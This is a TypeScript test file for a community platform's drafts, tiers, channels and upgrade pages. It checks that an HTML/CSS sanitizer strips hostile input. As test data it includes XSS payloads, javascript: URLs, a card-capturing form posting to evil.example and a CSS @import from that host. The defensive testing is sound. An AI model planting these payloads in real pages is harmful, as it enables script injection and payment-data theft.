import { subAccountMembers, withService, withUser, type UserTx } from "@asr/db";
import { sql } from "drizzle-orm";
import { randomBytes } from "node:crypto";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { createTestDb, type TestDb } from "../../db/test/helpers";
import {
  addMemberComment,
  communityFeed,
  createAgency,
  createCommunity,
  createCourse,
  createMemberPost,
  createProduct,
  createSubAccount,
  createTeamPost,
  currentChannels,
  currentTiers,
  discardCommunityDraft,
  draftChannels,
  draftDeleteUpgradePage,
  draftGroupVisibility,
  draftMenuTabs,
  draftSidebarLinks,
  draftSidebarPromo,
  draftThemePreset,
  draftTiers,
  draftUpgradePage,
  enrollByEmail,
  ensureGeneralCommunity,
  getCommunityDraft,
  getMemberTier,
  getUpgradePage,
  listTierMembers,
  portalLook,
  portalShell,
  publishCommunityDraft,
  setCommunityStatus,
  setMemberTier,
  setProductTier,
  studentSpace,
  studentTierBadges,
  studentUpgradePage,
  updateCourse,
} from "../src";

process.env.APP_ENCRYPTION_KEY ??= randomBytes(32).toString("base64");

let t: TestDb;
let owner: string;
let helper: string;
let agencyId: string;
let subAccountId: string;
let generalId: string;
let vip: string;
let inner: string;
let courseId: string;
let priya: string;
let ravi: string;
const as = <T>(fn: (tx: UserTx) => Promise<T>, user = owner) => withUser(t.admin, { sub: user }, fn);
const server = <T>(fn: (tx: UserTx) => Promise<T>) => withService(t.admin, fn);
const scope = () => ({ agencyId, subAccountId, userId: owner });
const contactId = async (email: string) => (await t.admin.execute<{ id: string }>(sql`select id from contacts where email = ${email}`))[0]!.id;
const productInput = (name: string) => ({ name, description: null, price: 999, currency: "INR" as const, provider: "razorpay" as const, tags: [], successMessage: null, redirectUrl: null });

beforeAll(async () => {
  t = await createTestDb();
  owner = await t.createUser("owner@example.com");
  helper = await t.createUser("helper@example.com");
  agencyId = await as((tx) => createAgency(tx, { name: "ASR", slug: "asr" }));
  subAccountId = await as((tx) => createSubAccount(tx, { agencyId, name: "Lets Conceive" }));
  await t.admin.insert(subAccountMembers).values({ agencyId, subAccountId, userId: helper, role: "user", modules: ["community"] });
  courseId = await as((tx) => createCourse(tx, scope(), "Bootcamp"));
  await as((tx) => updateCourse(tx, subAccountId, courseId, { title: "Bootcamp", description: "", coverImageUrl: "", status: "published" }));
  for (const [email, name] of [["priya@example.com", "Priya Sharma"], ["ravi@example.com", "Ravi Kumar"]] as const) {
    await as((tx) => enrollByEmail(tx, scope(), courseId, { email, name }));
  }
  [priya, ravi] = [await contactId("priya@example.com"), await contactId("ravi@example.com")];
  generalId = (await as((tx) => ensureGeneralCommunity(tx, { agencyId, subAccountId })))!;
  vip = await as((tx) => createCommunity(tx, scope(), "VIP lounge"));
  inner = await as((tx) => createCommunity(tx, scope(), "Inner circle"));
  for (const id of [vip, inner]) await as((tx) => setCommunityStatus(tx, subAccountId, id, "published"));
});

afterAll(async () => {
  await t?.cleanup();
});

describe("drafts", () => {
  it("keeps theme and sidebar changes away from members until they're published", async () => {
    const changes = await as((tx) => draftThemePreset(tx, scope(), "futuristic-dark"));
    expect(changes.map((c) => c.key)).toEqual(["theme"]);
    expect((await server((tx) => portalLook(tx, subAccountId)))!.theme).toBeNull();

    await as((tx) => draftMenuTabs(tx, scope(), [{ label: "Resources", url: "https://example.com/r" }]));
    await as((tx) => draftSidebarLinks(tx, scope(), [{ label: "Website", url: "https://example.com", icon: "globe", open_in_new_tab: true }]));
    await as((tx) => draftSidebarPromo(tx, scope(), { title: "Live call Friday", text: "Join us", button_label: "Book", button_url: "/calendar" }));
    expect(await server((tx) => portalShell(tx, subAccountId))).toEqual({ menu_tabs: [], promo: null, links: [] });

    // Someone who can't manage the account can't publish.
    await expect(as((tx) => publishCommunityDraft(tx, scope()), helper)).rejects.toThrow();

    const { published } = await as((tx) => publishCommunityDraft(tx, scope(), ["theme", "menu_tabs", "sidebar_links"]));
    expect(published.sort()).toEqual(["menu_tabs", "sidebar_links", "theme"]);
    const look = (await server((tx) => portalLook(tx, subAccountId)))!;
    expect((look.theme as { preset: string }).preset).toBe("futuristic-dark");
    // brand_color and accent_color follow the theme.
    expect(look.brandColor).toBe((look.theme as { colors: { primary: string } }).colors.primary);
    const shell = await server((tx) => portalShell(tx, subAccountId));
    expect(shell.menu_tabs).toEqual([{ label: "Resources", url: "https://example.com/r", new_tab: false }]);
    expect(shell.links).toMatchObject([{ label: "Website", url: "https://example.com", icon: "globe", open_in_new_tab: true }]);
    expect(shell.promo).toBeNull();

    // The promo is still waiting; discarding drops it.
    expect((await as((tx) => getCommunityDraft(tx, subAccountId))).changes.map((c) => c.key)).toEqual(["sidebar_promo"]);
    expect(await as((tx) => discardCommunityDraft(tx, scope()))).toEqual({ discarded: ["sidebar_promo"] });
    expect((await as((tx) => getCommunityDraft(tx, subAccountId))).changes).toEqual([]);
  });

  it("rejects bad shapes with plain messages", async () => {
    await expect(as((tx) => draftMenuTabs(tx, scope(), [{ label: "X", url: "javascript:alert(1)" }]))).rejects.toThrow(/https:\/\//);
    await expect(as((tx) => draftThemePreset(tx, scope(), "neon"))).rejects.toThrow(/no preset called neon/);
    await expect(as((tx) => draftTiers(tx, scope(), [{ name: "Gold", colour: "#fff" }]))).rejects.toThrow(/unknown field colour/);
  });
});

describe("tiers", () => {
  it("publishes tiers, grants the higher tier everything below it, and reports a member's change", async () => {
    const { tiers } = await as((tx) =>
      draftTiers(tx, scope(), [
        { name: "Silver", badge_color: "#9CA3AF", group_ids: [vip] },
        { name: "Gold", badge_color: "#d4a017", badge_icon: "crown", group_ids: [inner], course_ids: [courseId] },
      ]),
    );
    const [silver, gold] = tiers as unknown as [{ id: string }, { id: string }];
    // Not live yet: no tier to give.
    await expect(as((tx) => setMemberTier(tx, scope(), priya, gold.id))).rejects.toThrow(/no such published tier/);
    expect((await as((tx) => currentTiers(tx, subAccountId))).draft).toBe(true);

    await as((tx) => publishCommunityDraft(tx, scope()));
    const change = await as((tx) => setMemberTier(tx, scope(), priya, gold.id));
    expect(change.after?.name).toBe("Gold");
    expect(change.gained.groups.map((g) => g.name).sort()).toEqual(["Inner circle", "VIP lounge"]);

    const space = await server((tx) => studentSpace(tx, subAccountId, priya));
    expect(space.tier?.name).toBe("Gold");
    expect(space.groups.filter((g) => g.access).map((g) => g.name).sort()).toEqual(["Bootcamp", "Inner circle", "VIP lounge"].filter((n) => space.groups.some((g) => g.name === n)).sort());
    const badges = await server((tx) => studentTierBadges(tx, subAccountId, [priya, ravi]));
    expect(badges[priya]).toMatchObject({ label: "Gold", color: "#d4a017", icon: "crown" });
    expect(badges[ravi]).toBeUndefined();

    // Down to Silver: loses only what Gold alone gave.
    const down = await as((tx) => setMemberTier(tx, scope(), priya, silver.id));
    expect(down.lost.groups.map((g) => g.name)).toEqual(["Inner circle"]);
    expect((await as((tx) => listTierMembers(tx, subAccountId, subAccountId))).members).toMatchObject([{ contact_id: priya, tier: "Silver", source: "manual" }]);
    expect((await as((tx) => getMemberTier(tx, subAccountId, subAccountId, priya)))!.tier?.name).toBe("Silver");

    const product = await as((tx) => createProduct(tx, { agencyId, subAccountId }, productInput("Gold pass")));
    expect(await as((tx) => setProductTier(tx, scope(), product, gold.id))).toEqual({ product: "Gold pass", tier: "Gold" });
    expect((await as((tx) => currentTiers(tx, subAccountId))).tiers.find((x) => x.name === "Gold")!.products).toEqual([{ id: product, name: "Gold pass" }]);

    // Taking the tier away.
    const none = await as((tx) => setMemberTier(tx, scope(), priya, null));
    expect(none.after).toBeNull();
    expect(none.lost.groups.map((g) => g.name)).toEqual(["VIP lounge"]);
  });
});

describe("channels and locked groups", () => {
  it("applies posting rules, read-only and order from a published channel draft", async () => {
    const { channels: live } = await as((tx) => currentChannels(tx, subAccountId, subAccountId, generalId));
    const [first, ...rest] = live;
    const gold = (await as((tx) => currentTiers(tx, subAccountId))).tiers.find((x) => x.name === "Gold")!;
    await as((tx) =>
      draftChannels(tx, scope(), generalId, [
        ...rest.map((c) => ({ id: c.id, name: c.name, posting_rule: c.posting_rule, emoji: c.emoji })),
        { id: first!.id, name: first!.name, posting_rule: "team", description: "News from the team", icon: "megaphone" },
        { name: "Gold lounge", posting_rule: "tier", post_tier_ids: [gold.id], icon: "crown" },
        { name: "Rules", read_only: true, read_only_note: "Read these first", icon: "scroll-text" },
      ]),
    );
    await as((tx) => publishCommunityDraft(tx, scope()));
    const feed = (await server((tx) => communityFeed(tx, subAccountId, ravi, generalId, null)))!;
    const lounge = feed.channels.find((c) => c.name === "Gold lounge")!;
    const rules = feed.channels.find((c) => c.name === "Rules")!;
    expect(feed.channels.at(-1)?.name).toBe("Rules");
    expect(lounge).toMatchObject({ icon: "crown", posting_rule: "tier", can_post: false });
    expect(rules).toMatchObject({ read_only: true, read_only_note: "Read these first", can_post: false });

    await expect(server((tx) => createMemberPost(tx, subAccountId, ravi, { channelId: lounge.id, title: "", body: "Hi" }))).rejects.toThrow("You can't post in this channel.");
    await as((tx) => setMemberTier(tx, scope(), ravi, gold.id));
    await server((tx) => createMemberPost(tx, subAccountId, ravi, { channelId: lounge.id, title: "", body: "Hello gold" }));

    const post = await as((tx) => createTeamPost(tx, scope(), generalId, { channelId: rules.id, title: "Rules", body: "Be kind" }));
    await expect(server((tx) => addMemberComment(tx, subAccountId, ravi, post, "ok"))).rejects.toThrow("This channel is read-only.");
  });

  it("hides a hidden locked group from members who can't open it", async () => {
    await as((tx) => setMemberTier(tx, scope(), ravi, null));
    expect((await server((tx) => studentSpace(tx, subAccountId, ravi))).groups.map((g) => g.id)).toContain(inner);
    await as((tx) => draftGroupVisibility(tx, scope(), inner, "hide"));
    expect((await server((tx) => studentSpace(tx, subAccountId, ravi))).groups.map((g) => g.id)).toContain(inner);
    await as((tx) => publishCommunityDraft(tx, scope()));
    expect((await server((tx) => studentSpace(tx, subAccountId, ravi))).groups.map((g) => g.id)).not.toContain(inner);
    expect(await server((tx) => studentUpgradePage(tx, subAccountId, ravi, inner))).toBeNull();
    await expect(as((tx) => draftGroupVisibility(tx, scope(), generalId, "hide"))).rejects.toThrow(/main community can't be locked/);
  });
});

describe("upgrade pages", () => {
  it("cleans the page's own HTML, checks the button's product and shows it to members once published", async () => {
    const product = await as((tx) => createProduct(tx, { agencyId, subAccountId }, productInput("VIP pass")));
    const content = { hero: { title: "Join the VIP lounge" }, inside: [{ icon: "video", title: "Weekly calls" }], cta: { label: "Join now", type: "checkout", product_id: product } };
    await expect(
      as((tx) => draftUpgradePage(tx, scope(), vip, { content: { ...content, cta: { label: "Join", type: "checkout", product_id: crypto.randomUUID() } } })),
    ).rejects.toThrow(/isn't one of this account's products/);
    const { page } = await as((tx) =>
      draftUpgradePage(tx, scope(), vip, {
        content,
        html: `<section class="x" onclick="steal()"><h2>Hi</h2><script>alert(1)</script><form action="https://evil.example"><input name="card"></form><a href="javascript:alert(1)">x</a><img src="http://insecure.example/a.png"></section>`,
        css: `@import url(https://evil.example/x.css); .x { background: url(javascript:alert(1)); position: fixed; color: red }`,
      }),
    );
    expect(page.html).toBe(`<section class="x"><h2>Hi</h2><a>x</a></section>`);
    expect(page.css).not.toMatch(/import|javascript|fixed/);
    expect(page.css).toMatch(/color: red/);
    expect((await server((tx) => studentUpgradePage(tx, subAccountId, ravi, vip)))!.page).toBeNull();

    await as((tx) => publishCommunityDraft(tx, scope()));
    const shown = (await server((tx) => studentUpgradePage(tx, subAccountId, ravi, vip)))!;
    expect(shown.access).toBe(false);
    expect(shown.page?.content.cta).toMatchObject({ type: "checkout", product_id: product });
    expect(JSON.stringify(shown)).not.toMatch(/Hello gold/);

    await as((tx) => draftDeleteUpgradePage(tx, scope(), vip));
    expect((await as((tx) => getUpgradePage(tx, subAccountId, subAccountId, vip)))!.deleted).toBe(true);
    await as((tx) => publishCommunityDraft(tx, scope()));
    expect(await as((tx) => getUpgradePage(tx, subAccountId, subAccountId, vip))).toBeNull();
  });
});
